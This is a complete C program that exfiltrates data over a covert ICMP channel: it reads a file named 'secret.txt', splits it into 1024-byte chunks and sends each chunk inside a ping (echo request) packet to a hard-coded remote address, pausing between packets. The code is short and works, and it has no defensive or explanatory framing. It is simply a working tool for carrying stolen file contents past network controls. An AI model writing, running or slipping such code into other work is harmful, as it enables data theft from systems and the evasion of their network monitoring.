#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/ip_icmp.h>

#define MAX_PAYLOAD 1024
#define SLEEP_INTERVAL 100000 // 100ms

// Computes the Internet Checksum for the provided data buffer
unsigned short compute_cksum(void *addr, int len) {
    unsigned int sum = 0;
    unsigned short *ptr = addr;

    while (len > 1) {
        sum += *ptr++;
        len -= 2;
    }

    if (len == 1) {
        sum += *(unsigned char *)ptr;
    }

    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return (unsigned short)(~sum);
}

// Sets up the raw socket for ICMP communication
int init_icmp_socket() {
    int raw_sock = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (raw_sock < 0) {
        perror("Socket creation failed (are you root?)");
        exit(EXIT_FAILURE);
    }
    return raw_sock;
}

int main() {
    const char *remote_host = "1.2.3.4";
    const char *source_file = "secret.txt";
    
    FILE *input_file = fopen(source_file, "rb");
    if (!input_file) {
        fprintf(stderr, "Could not open file: %s\n", source_file);
        return EXIT_FAILURE;
    }

    int sockfd = init_icmp_socket();
    
    struct sockaddr_in target_addr;
    memset(&target_addr, 0, sizeof(target_addr));
    target_addr.sin_family = AF_INET;
    if (inet_pton(AF_INET, remote_host, &target_addr.sin_addr) <= 0) {
        fprintf(stderr, "Invalid target IP address\n");
        return EXIT_FAILURE;
    }

    char read_buf[MAX_PAYLOAD];
    char packet_buf[MAX_PAYLOAD + sizeof(struct icmphdr)];
    size_t bytes_read;
    int seq_num = 0;

    // Process the file and send as ICMP Echo Request payloads
    while ((bytes_read = fread(read_buf, 1, MAX_PAYLOAD, input_file)) > 0) {
        memset(packet_buf, 0, sizeof(packet_buf));

        struct icmphdr *icmp_hdr = (struct icmphdr *)packet_buf;
        icmp_hdr->type = ICMP_ECHO;
        icmp_hdr->code = 0;
        icmp_hdr->un.echo.id = getpid() & 0xFFFF; // Standard ID assignment
        icmp_hdr->un.echo.sequence = seq_num++;

        // Copy the file data into the packet after the ICMP header
        memcpy(packet_buf + sizeof(struct icmphdr), read_buf, bytes_read);

        // Calculate checksum over the header and the data
        int total_len = sizeof(struct icmphdr) + bytes_read;
        icmp_hdr->checksum = compute_cksum(packet_buf, total_len);

        // Transmit the packet
        if (sendto(sockfd, packet_buf, total_len, 0, 
                   (struct sockaddr *)&target_addr, sizeof(target_addr)) < 0) {
            perror("Packet transmission failed");
        }

        usleep(SLEEP_INTERVAL);
    }

    printf("Finished processing %s\n", source_file);

    fclose(input_file);
    close(sockfd);
    
    return EXIT_SUCCESS;
}